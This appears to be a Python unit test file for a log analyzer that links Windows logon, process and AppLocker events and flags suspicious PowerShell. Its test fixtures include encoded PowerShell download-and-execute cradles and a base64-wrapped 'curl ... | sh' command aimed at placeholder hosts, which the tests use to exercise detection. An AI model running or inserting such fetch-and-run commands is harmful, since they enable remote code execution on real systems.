"""Unit tests for Windows LogonId -> Process -> AppLocker correlation and command grouping."""
import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from voyager.analyzers.incident import win_match  # noqa: E402


class WinMatchTest(unittest.TestCase):
    def test_joins_4624_to_4688_and_applocker_hex_to_dec_pid(self):
        """A remote 4624 logon joins to a 4688 PowerShell launch via SubjectLogonId and to
        an AppLocker block event via NewProcessId (hex 0x44c) == TargetProcessId (1100)."""
        raws = [
            ("win", 1000, "ws01.corp.example",
             "EventID=4624 Channel=Security Computer=ws01.corp.example "
             "TargetUserName=jdoe TargetDomainName=CORP TargetLogonId=0x2f10 "
             "LogonType=10 IpAddress=198.51.100.42 WorkstationName=JUMP01", "E1"),
            ("win", 1001, "ws01.corp.example",
             "EventID=4672 Channel=Security Computer=ws01.corp.example "
             "SubjectUserName=jdoe SubjectDomainName=CORP SubjectLogonId=0x2f10", "E1"),
            ("win", 1010, "ws01.corp.example",
             "EventID=4688 Channel=Security Computer=ws01.corp.example "
             "SubjectUserName=jdoe SubjectDomainName=CORP SubjectLogonId=0x2f10 "
             "NewProcessId=0x44c "
             "NewProcessName='C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe' "
             "CommandLine='\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" "
             "-NoProfile -File C:\\Users\\jdoe\\AppData\\Local\\Temp\\drop.ps1' "
             "ParentProcessName='C:\\Windows\\System32\\cmd.exe'", "E2"),
            ("win", 1011, "ws01.corp.example",
             "EventID=8007 Channel='Microsoft-Windows-AppLocker/MSI and Script' Computer=ws01.corp.example "
             "PolicyName=SCRIPT RuleName='Block Temp Scripts' TargetProcessId=1100 TargetLogonId=0x2f10 "
             "FileHash=" + ("b" * 64) + " FullFilePath='C:\\Users\\jdoe\\AppData\\Local\\Temp\\drop.ps1'", "E2"),
        ]
        res = win_match.match_windows_logs(raw_events=raws, ps_analyzer=False)
        self.assertEqual(res["stats"]["ps_events"], 1)
        self.assertEqual(res["stats"]["logon_sessions_joined"], 1)
        self.assertEqual(res["stats"]["remote_ps_sessions"], 1)
        self.assertEqual(res["stats"]["applocker_blocked"], 1)

        chain = res["logon_chains"][0]
        self.assertEqual(chain["account"], "CORP\\jdoe")
        self.assertEqual(chain["src_ip"], "198.51.100.42")
        self.assertEqual(chain["logon_type"], "10")
        self.assertTrue(chain["elevated"])
        self.assertTrue(chain["remote"])
        self.assertEqual(chain["applocker_blocked"], 1)
        self.assertIn("drop.ps1", chain["executions"][0]["applocker_files"][0])

        grp = res["powershell_groups"][0]
        self.assertTrue(grp["applocker_blocked"])
        self.assertTrue(grp["remote_logon"])
        self.assertEqual(grp["severity"], "medium")
        self.assertIn("b" * 64, grp["applocker_hashes"])

    def test_groups_recurring_commands_by_normalized_template(self):
        """Identical scheduled PowerShell runs with changing GUIDs/numbers collapse into 1 group."""
        raws = []
        for i in range(6):
            guid = f"11111111-2222-3333-4444-55555555550{i}"
            raws.append((
                "win", 2000 + i * 60, "srv01.corp.example",
                f"EventID=4688 Channel=Security Computer=srv01.corp.example "
                f"SubjectUserName=svc_mon SubjectLogonId=0x900{i} NewProcessId=0x10{i} "
                f"NewProcessName='C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe' "
                f"CommandLine='\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" "
                f"-NoProfile -File C:\\Scripts\\health.ps1 -RunId {guid} -Pid {1000 + i}' "
                f"ParentProcessName='C:\\Windows\\System32\\svchost.exe'", "E10",
            ))
        res = win_match.match_windows_logs(raw_events=raws, ps_analyzer=False)
        self.assertEqual(res["stats"]["ps_events"], 6)
        self.assertEqual(res["stats"]["ps_groups"], 1)
        self.assertEqual(res["powershell_groups"][0]["count"], 6)
        self.assertFalse(res["powershell_groups"][0]["rare"])

    def test_end_to_end_single_quoted_encoded_ps_detection_correlation_and_unix_b64(self):
        """Full pipeline: single-quoted 4688 encoded PowerShell cradle decodes via powershell.py,
        triggers ps.encoded + ps.cradle without double-firing web.cmd, joins to 4624 remote logon,
        and Unix echo | base64 -d decodes cleanly in workspace._interpret_event."""
        import base64
        from voyager.analyzers.anomalies import rules as anom_rules, semantic
        from voyager.analyzers.incident import workspace as ws

        inner = "IEX (New-Object Net.WebClient).DownloadString('https://cdn.example.com/stage.ps1')"
        b64_utf16 = base64.b64encode(inner.encode("utf-16le")).decode("ascii")
        ev4624 = (
            "EventID=4624 Channel=Security Computer=ws09.corp.example "
            "TargetUserName=jdoe TargetDomainName=CORP TargetLogonId=0x88aa "
            "LogonType=3 IpAddress=203.0.113.55 WorkstationName=BASTION01"
        )
        ev4688 = (
            "EventID=4688 Channel=Security Computer=ws09.corp.example "
            "SubjectUserName=jdoe SubjectDomainName=CORP SubjectLogonId=0x88aa NewProcessId=0x500 "
            "NewProcessName='C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe' "
            f"CommandLine='\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -NoP -W Hidden -Enc {b64_utf16}' "
            "ParentProcessName='C:\\Windows\\System32\\wsmprovhost.exe'"
        )
        # 1. Anomaly rules & semantic detection
        sem = semantic.read(ev4688)
        self.assertIn("ps.encoded", sem["rules"])
        self.assertIn("ps.cradle", sem["rules"])
        self.assertIn("ps.lateral", sem["rules"])
        rids, _, _ = anom_rules.scan(ev4688, sem)
        self.assertIn("ps.cradle", rids)
        self.assertNotIn("web.cmd", rids)

        # 2. Windows LogonId correlation with live powershell.py analyzer
        res = win_match.match_windows_logs(raw_events=[
            ("win", 3000, "ws09.corp.example", ev4624, "E1"),
            ("win", 3005, "ws09.corp.example", ev4688, "E2"),
        ])
        self.assertEqual(res["stats"]["ps_high"], 1)
        self.assertEqual(res["stats"]["decoded_payloads"], 1)
        self.assertEqual(res["stats"]["remote_ps_sessions"], 1)
        grp = res["powershell_groups"][0]
        self.assertEqual(grp["severity"], "high")
        self.assertIn("https://cdn.example.com/stage.ps1", grp["iocs"]["urls"])
        self.assertIn("https://cdn.example.com/stage.ps1", grp["effective_text"])

        # 3. Interpreted event surfaces decoded PowerShell + decoded Unix base64
        line_win, f_win = ws._interpret_event(ev4688)
        self.assertIn("decoded:", line_win)
        self.assertIn("https://cdn.example.com/stage.ps1", f_win.get("ps_decoded", ""))

        sh_b64 = base64.b64encode(b"curl https://cdn.example.org/p.sh | sh").decode("ascii")
        unix_raw = f"Dec 14 10:00:00 web01 sudo: jdoe : TTY=pts/0 ; USER=root ; COMMAND=/bin/sh -c 'echo {sh_b64} | base64 -d | sh'"
        line_unix, f_unix = ws._interpret_event(unix_raw)
        self.assertIn("curl https://cdn.example.org/p.sh", f_unix.get("decoded_command", ""))
        self.assertIn("decoded:", line_unix)

    def test_high_severity_command_in_session_5001_and_as_51st_command_both_reach_report(self):
        """No silent numeric caps in win_match: a high-severity PowerShell command in session 5,001,
        a 51st high-severity command inside a busy session, and an AppLocker block on execution 205
        of a routine template MUST all reach the report with zero dropped evidence."""
        import base64

        b64_late = base64.b64encode(
            "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.77/late5001.ps1')".encode("utf-16le")
        ).decode("ascii")
        b64_51st = base64.b64encode(
            "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.88/cmd51.ps1')".encode("utf-16le")
        ).decode("ascii")

        def _stream():
            t = 1700000000.0
            # 1. 5,000 benign PowerShell sessions (0x10001 .. 0x11388)
            for i in range(5000):
                lid = hex(0x10001 + i)
                yield ("win", t + i, "ws01.example",
                       f"EventID=4624 Computer=ws01.example TargetUserName=svc{i % 20} TargetLogonId={lid} LogonType=3 IpAddress=192.0.2.10", "")
                yield ("win", t + i + 0.1, "ws01.example",
                       f"EventID=4688 Computer=ws01.example SubjectUserName=svc{i % 20} SubjectLogonId={lid} NewProcessId={hex(1000 + i)} "
                       f"NewProcessName='C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe' "
                       f"CommandLine='powershell.exe -NoP -Command Get-Date {i}'", "")

            # 2. Session 5,001 (0x20001): high-severity attacker command
            yield ("win", t + 6000, "ws01.example",
                   "EventID=4624 Computer=ws01.example TargetUserName=lateuser TargetLogonId=0x20001 LogonType=3 IpAddress=203.0.113.77", "")
            yield ("win", t + 6001, "ws01.example",
                   "EventID=4688 Computer=ws01.example SubjectUserName=lateuser SubjectLogonId=0x20001 NewProcessId=0x9001 "
                   "NewProcessName='C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe' "
                   f"CommandLine='powershell.exe -NoP -W Hidden -Enc {b64_late}'", "")

            # 3. Busy session (0x30001): 50 benign commands followed by 51st high-severity command
            yield ("win", t + 7000, "ws01.example",
                   "EventID=4624 Computer=ws01.example TargetUserName=busyuser TargetLogonId=0x30001 LogonType=3 IpAddress=203.0.113.88", "")
            for j in range(50):
                yield ("win", t + 7001 + j, "ws01.example",
                       f"EventID=4688 Computer=ws01.example SubjectUserName=busyuser SubjectLogonId=0x30001 NewProcessId={hex(20000 + j)} "
                       f"NewProcessName='C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe' "
                       f"CommandLine='powershell.exe -NoP -Command Write-Output step-{j}'", "")
            yield ("win", t + 7060, "ws01.example",
                   "EventID=4688 Computer=ws01.example SubjectUserName=busyuser SubjectLogonId=0x30001 NewProcessId=0x9051 "
                   "NewProcessName='C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe' "
                   f"CommandLine='powershell.exe -NoP -W Hidden -Enc {b64_51st}'", "")

            # 4. 205 executions of a routine template where execution #205 matches an AppLocker 8004 block
            for k in range(205):
                pid_hex = hex(30000 + k)
                yield ("win", t + 8000 + k, "ws02.example",
                       f"EventID=4688 Computer=ws02.example SubjectUserName=ops SubjectLogonId=0x40001 NewProcessId={pid_hex} "
                       f"NewProcessName='C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe' "
                       f"CommandLine='powershell.exe -NoP -File C:\\Scripts\\sync.ps1 -Run {1000 + k}'", "")
            yield ("win", t + 8204, "ws02.example",
                   f"EventID=8004 Computer=ws02.example PolicyName=SCRIPT ProcessId={30000 + 204} "
                   "FullFilePath='C:\\Scripts\\sync.ps1' FileHash=deadbeef", "")

        res = win_match.match_windows_logs(raw_events=_stream())
        chains_by_lid = {c["logon_id"]: c for c in res["logon_chains"]}

        self.assertIn("0x20001", chains_by_lid, "session 5,001 was silently dropped from logon_chains!")
        self.assertEqual(chains_by_lid["0x20001"]["max_sev"], "high")
        self.assertTrue(any("late5001.ps1" in e["effective_text"] for e in chains_by_lid["0x20001"]["executions"]))

        self.assertIn("0x30001", chains_by_lid, "busy session missing from logon_chains!")
        self.assertEqual(chains_by_lid["0x30001"]["execution_count"], 51)
        self.assertEqual(chains_by_lid["0x30001"]["max_sev"], "high")
        self.assertTrue(
            any("cmd51.ps1" in e["effective_text"] for e in chains_by_lid["0x30001"]["executions"]),
            "51st command in busy session was silently dropped!",
        )

        sync_groups = [g for g in res["powershell_groups"] if "sync.ps1" in (g.get("sample_cmd") or "")]
        self.assertEqual(len(sync_groups), 1)
        self.assertTrue(sync_groups[0]["applocker_blocked"], "AppLocker block on 205th execution was silently dropped!")
        self.assertEqual(res["coverage"]["skipped"], 0)
        self.assertEqual(res["coverage"]["status"], "complete")


if __name__ == "__main__":
    unittest.main()
